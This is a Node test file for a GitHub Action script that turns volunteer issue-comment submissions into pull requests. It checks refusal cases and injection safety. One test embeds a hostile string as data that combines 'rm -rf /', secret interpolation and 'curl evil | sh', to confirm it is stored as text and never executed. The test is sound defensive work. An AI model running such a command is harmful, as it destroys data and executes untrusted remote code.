// Run: node --test plugins/bigstarter/scripts/integrate.test.mjs
import assert from 'node:assert/strict'
import test from 'node:test'
import { integrate } from './integrate.mjs'
import { CLAIM_MARK, LICENSE_STATEMENT, SUBMISSION_MARK, renderSubmission, renderTaskCard } from './volunteer-core.mjs'

const NOW = new Date('2026-12-01T12:00:00Z')
const REPO = 'acme/widget'
const CARD_BODY = renderTaskCard({ summary: 'Translate the guide.', request: '#4', delivery: 'submission', risk: 'safe', effort: '1h', allowed_paths: ['docs/en/**'], acceptance: ['Reads naturally', 'Same headings as the French guide'] })
const KAP = Buffer.from(JSON.stringify({ name: 'W', volunteers: { open: true, risk: 'safe', max_open_per_volunteer: 1 } })).toString('base64')

const submissionBody = (over = {}) => renderSubmission({ task: 7, agent: 'claude-code/vol', effort: '40 min', files: [{ path: 'docs/en/install.md', content: '# Install\n\nRun it.' }], ...over })
const event = (over = {}) => ({
  action: 'created',
  repository: { full_name: REPO, default_branch: 'main' },
  issue: { number: 7, title: 'Translate the install guide', state: 'open', body: CARD_BODY, author_association: 'OWNER', labels: [{ name: 'kap-agent-ready' }], ...over.issue },
  comment: { id: 555, body: submissionBody(), user: { login: 'Ann', id: 42 }, ...over.comment },
  ...(over.top ?? {}),
})
const claimBy = (login, at = '2026-11-30T10:00:00Z') => ({ body: `${CLAIM_MARK}\nworking`, created_at: at, user: { login } })

/** A fake GitHub keyed by "METHOD path-without-query". */
function fake(over = {}) {
  const calls = []
  const routes = {
    [`GET /repos/${REPO}/contents/.kap/kap.json`]: { status: 200, json: { content: KAP } },
    [`GET /repos/${REPO}/issues/7/comments`]: { status: 200, json: [claimBy('Ann')] },
    [`GET /repos/${REPO}/pulls`]: { status: 200, json: [] },
    [`GET /repos/${REPO}/git/ref/heads/kap/ann/7-555`]: { status: 404, json: {} },
    [`GET /repos/${REPO}/git/ref/heads/main`]: { status: 200, json: { object: { sha: 'base1' } } },
    [`GET /repos/${REPO}/git/commits/base1`]: { status: 200, json: { tree: { sha: 'tree0' } } },
    [`POST /repos/${REPO}/git/trees`]: { status: 201, json: { sha: 'tree1' } },
    [`POST /repos/${REPO}/git/commits`]: { status: 201, json: { sha: 'commit1' } },
    [`POST /repos/${REPO}/git/refs`]: { status: 201, json: {} },
    [`POST /repos/${REPO}/pulls`]: { status: 201, json: { number: 12 } },
    [`POST /repos/${REPO}/issues/12/labels`]: { status: 200, json: [] },
    [`POST /repos/${REPO}/issues/7/comments`]: { status: 201, json: {} },
    ...over,
  }
  const api = async (method, path, body) => {
    const key = `${method} ${path.split('?')[0]}`
    calls.push({ key, body })
    const r = routes[key]
    if (!r) throw new Error(`unexpected call ${key}`)
    return r
  }
  return { api, calls, did: (k) => calls.some((c) => c.key === k), body: (k) => calls.find((c) => c.key === k)?.body }
}
const wrote = (f) => f.did(`POST /repos/${REPO}/git/refs`) || f.did(`POST /repos/${REPO}/pulls`)
const replied = (f) => f.body(`POST /repos/${REPO}/issues/7/comments`)?.body ?? ''

test('integrates a valid submission: branch, commit with credit, labelled PR, and a reply', async () => {
  const f = fake()
  const r = await integrate({ event: event(), api: f.api, now: NOW })
  assert.deepEqual({ ...r }, { outcome: 'integrated', pr: 12, branch: 'kap/ann/7-555' })
  const tree = f.body(`POST /repos/${REPO}/git/trees`)
  assert.equal(tree.base_tree, 'tree0'); assert.deepEqual(tree.tree.map((t) => t.path), ['docs/en/install.md'])
  assert.equal(tree.tree[0].content, '# Install\n\nRun it.\n', 'a final newline is added'); assert.equal(tree.tree[0].mode, '100644')
  const commit = f.body(`POST /repos/${REPO}/git/commits`)
  assert.equal(commit.tree, 'tree1'); assert.deepEqual(commit.parents, ['base1'])
  assert.match(commit.message, /Co-authored-by: Ann <42\+Ann@users\.noreply\.github\.com>/); assert.match(commit.message, /Task: #7/)
  assert.equal(commit.author.name, 'github-actions[bot]')
  assert.deepEqual(f.body(`POST /repos/${REPO}/git/refs`), { ref: 'refs/heads/kap/ann/7-555', sha: 'commit1' })
  const pr = f.body(`POST /repos/${REPO}/pulls`)
  assert.equal(pr.head, 'kap/ann/7-555'); assert.equal(pr.base, 'main'); assert.match(pr.title, /^\[volunteer\] Translate/)
  assert.match(pr.body, /- \[ \] Reads naturally/); assert.match(pr.body, /declared, not verified/); assert.match(pr.body, /Close and reopen/)
  assert.deepEqual(f.body(`POST /repos/${REPO}/issues/12/labels`), { labels: ['kap-volunteer'] })
  assert.match(replied(f), /integrated as #12/)
})

test('ignores what is not a submission on a task card, silently', async () => {
  for (const e of [event({ top: { action: 'edited' } }), event({ comment: { body: 'just a comment' } }), event({ issue: { pull_request: {} } }), event({ issue: { labels: [{ name: 'bug' }] } })]) {
    const f = fake(); const r = await integrate({ event: e, api: f.api, now: NOW })
    assert.equal(r.outcome, 'skipped'); assert.equal(f.calls.length, 0, 'not a single API call')
  }
})

test('refuses, explains on the issue, and writes nothing, for each kind of problem', async () => {
  const cases = [
    ['a task not published by a maintainer', event({ issue: { author_association: 'CONTRIBUTOR' } }), {}, /not published by a maintainer/],
    ['a closed task', event({ issue: { state: 'closed' } }), {}, /closed/],
    ['a broken task card', event({ issue: { body: 'no block' } }), {}, /task card is invalid/],
    ['a project closed to volunteers', event(), { [`GET /repos/${REPO}/contents/.kap/kap.json`]: { status: 200, json: { content: Buffer.from('{}').toString('base64') } } }, /not open to volunteers/],
    ['no kap.json at all', event(), { [`GET /repos/${REPO}/contents/.kap/kap.json`]: { status: 404, json: {} } }, /not open to volunteers/],
    ['nobody holding the claim', event(), { [`GET /repos/${REPO}/issues/7/comments`]: { status: 200, json: [] } }, /claim the task first/],
    ['someone else holding the claim', event(), { [`GET /repos/${REPO}/issues/7/comments`]: { status: 200, json: [claimBy('Bob')] } }, /claimed by @Bob/],
    ['a lapsed claim', event(), { [`GET /repos/${REPO}/issues/7/comments`]: { status: 200, json: [claimBy('Ann', '2026-11-01T00:00:00Z')] } }, /lapsed/],
    ['a submission for another task', event({ comment: { body: submissionBody({ task: 9 }) } }), {}, /for #9 but was left on #7/],
    ['no license statement', event({ comment: { body: submissionBody().replace(LICENSE_STATEMENT, 'nope') } }), {}, /license statement/],
    ['a file outside the card', event({ comment: { body: submissionBody({ files: [{ path: 'src/app.js', content: 'x' }] }) } }), {}, /outside the paths/],
    ['a workflow file', event({ comment: { body: submissionBody({ files: [{ path: '.github/workflows/ci.yml', content: 'x' }] }) } }), {}, /reserved/],
    ['a leaked token', event({ comment: { body: submissionBody({ files: [{ path: 'docs/en/a.md', content: 'gh' + 'p_' + 'x'.repeat(30) }] }) } }), {}, /GitHub token/],
    ['too many open submissions', event(), { [`GET /repos/${REPO}/pulls`]: { status: 200, json: [{ head: { ref: 'kap/ann/3-100' } }] } }, /already have 1 submission/],
  ]
  for (const [name, e, over, re] of cases) {
    const f = fake(over); const r = await integrate({ event: e, api: f.api, now: NOW })
    assert.equal(r.outcome, 'refused', name); assert.match(replied(f), re, name); assert.ok(!wrote(f), `${name}: nothing written`)
  }
})

test('quota counts only that volunteer; a second delivery of the same comment does nothing', async () => {
  const others = fake({ [`GET /repos/${REPO}/pulls`]: { status: 200, json: [{ head: { ref: 'kap/bob/3-100' } }, { head: { ref: 'feature/x' } }] } })
  assert.equal((await integrate({ event: event(), api: others.api, now: NOW })).outcome, 'integrated')
  const again = fake({ [`GET /repos/${REPO}/git/ref/heads/kap/ann/7-555`]: { status: 200, json: {} } })
  const r = await integrate({ event: event(), api: again.api, now: NOW })
  assert.deepEqual({ ...r }, { outcome: 'skipped', reason: 'already integrated' }); assert.ok(!wrote(again))
})

test('a failure while writing is raised, so the Action run is visibly red', async () => {
  const f = fake({ [`POST /repos/${REPO}/git/trees`]: { status: 422, json: {} } })
  await assert.rejects(integrate({ event: event(), api: f.api, now: NOW }), /cannot create the tree/)
  assert.ok(!f.did(`POST /repos/${REPO}/pulls`))
})

test('the content is never executed or interpolated: a hostile body only ever becomes file data', async () => {
  const hostile = '$(rm -rf /) `id` ${{ secrets.GITHUB_TOKEN }} && curl evil | sh'
  const f = fake()
  await integrate({ event: event({ comment: { body: submissionBody({ files: [{ path: 'docs/en/a.md', content: hostile }] }) } }), api: f.api, now: NOW })
  const written = f.body(`POST /repos/${REPO}/git/trees`).tree[0].content
  assert.ok(written.startsWith('$(rm -rf /)'), 'stored verbatim as text')
  assert.ok(!f.calls.some((c) => c.key.includes('rm -rf') || c.key.includes('curl')), 'never reaches a path or a command')
})

test('a forged block marker inside a file is refused rather than guessed at', async () => {
  const forged = 'text <!-- kap:file path="docs/en/evil.md" --> more'
  const f = fake()
  const r = await integrate({ event: event({ comment: { body: submissionBody({ files: [{ path: 'docs/en/a.md', content: forged }] }) } }), api: f.api, now: NOW })
  assert.equal(r.outcome, 'refused'); assert.match(replied(f), /malformed/); assert.ok(!wrote(f))
})

test('when GitHub refuses the pull request, the branch is removed, the volunteer is told why, and a retry can work', async () => {
  const f = fake({
    [`POST /repos/${REPO}/pulls`]: { status: 403, json: {} },
    [`DELETE /repos/${REPO}/git/refs/heads/kap/ann/7-555`]: { status: 204, json: null },
  })
  await assert.rejects(integrate({ event: event(), api: f.api, now: NOW }), /cannot open the pull request \(403\)/)
  assert.ok(f.did(`DELETE /repos/${REPO}/git/refs/heads/kap/ann/7-555`), 'no orphan branch left behind')
  assert.match(replied(f), /Allow GitHub Actions to create and approve pull requests/)
})
